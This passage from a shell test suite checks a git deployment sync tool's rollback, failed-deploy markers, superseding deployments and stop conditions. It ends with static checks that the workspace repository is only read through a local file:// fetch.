  check "sync: $mode shows rollback wait" grep -Fq "waiting up to 5 minutes" "$T/screen"
  check "sync: $mode rollback finished" test -f "$T/rolled-back"
  check "sync: $mode restored HEAD" test "$(git -C "$T/prod" rev-parse HEAD)" = "$old"
  rm "$T/started" "$T/rolled-back"
done
rm "$T/slow"
touch "$T/crash"
sync_stop "deploy failed; check the private sync log"
check "sync: unfinished deploy recorded" test "$(cat "$T/state/sync-deploying")" = "$new"
check "sync: HEAD already advanced" test "$(git -C "$T/prod" rev-parse HEAD)" = "$new"
rm "$T/crash"
sync_test
check "sync: marker cleared" test ! -e "$T/state/sync-deploying"
sync_test
check "sync: retry deploys only once" test "$(cat "$T/calls")" = "$new"
check "sync: no request written" test "$(cat "$T/work/.deploy/request")" = "$old"
check "sync: no result written" test ! -e "$T/work/.deploy/result-$new"
# A later normal deployment can supersede a failed sync without retrying it.
echo second >>"$T/pr/BACKLOG.md"
git -C "$T/pr" commit -qam second
git -C "$T/pr" push -q origin main
if DEPLOY_EXIT=1 sync_test; then exit 1; fi
failed_sha=$(git -C "$T/pr" rev-parse HEAD)
check "sync: failed SHA recorded before normal deployment" test "$(cat "$T/state/sync-deploying")" = "$failed_sha"
later=$(commit_work web/index.html later)
request "$later"
run
check "sync: normal deployment advances production" test "$(status_of "$later")" = ok
check "sync: production includes failed SHA" test "$(git -C "$T/prod" rev-parse HEAD)" = "$later"
git -C "$T/pr" pull -q --ff-only origin main
echo third >>"$T/pr/BACKLOG.md"
git -C "$T/pr" commit -qam third
git -C "$T/pr" push -q origin main
new=$(git -C "$T/pr" rev-parse HEAD)
sync_test
check "sync: obsolete marker removed" test ! -e "$T/state/sync-deploying"
check "sync: latest backlog deployed" test "$(git -C "$T/prod" rev-parse HEAD)" = "$new"
check "sync: no obsolete redeploy" test "$(tail -n 2 "$T/calls")" = "$(printf '%s\n%s' "$later" "$new")"
echo change >>"$T/pr/README.md"
git -C "$T/pr" add .
git -C "$T/pr" commit -qm other
git -C "$T/pr" push -q origin main
sync_stop "expected only BACKLOG.md"
check "sync: even allowed non-backlog files stop" test "$(git -C "$T/work" rev-parse HEAD)" = "$new"

fi

# The only git operation on the workspace is a file:// fetch
check "static: no git -C \"\$REPO\"" sh -c "! grep -nE 'git[^#]*-C *\"?\\\$\\{?REPO' '$SCRIPT'"
check "static: \$REPO is never used with --git-dir, --work-tree or cd" sh -c "! grep -nE '(--git-dir|--work-tree|GIT_DIR|GIT_WORK_TREE)=\"?\\\$\\{?REPO|cd +\"?\\\$\\{?REPO' '$SCRIPT'"
check "static: the only git line with \$REPO is the file:// fetch" sh -c "[ \"\$(grep -E '^[^#]*(git|bgit) .*\\\$\\{?REPO' '$SCRIPT' | grep -vc 'fetch .*\"file://\\\$REPO\"')\" -eq 0 ]"

chmod -R u+w "$TOP" && rm -r "$TOP"
echo
echo "pass $PASS / fail $FAIL"
[ "$FAIL" -eq 0 ]
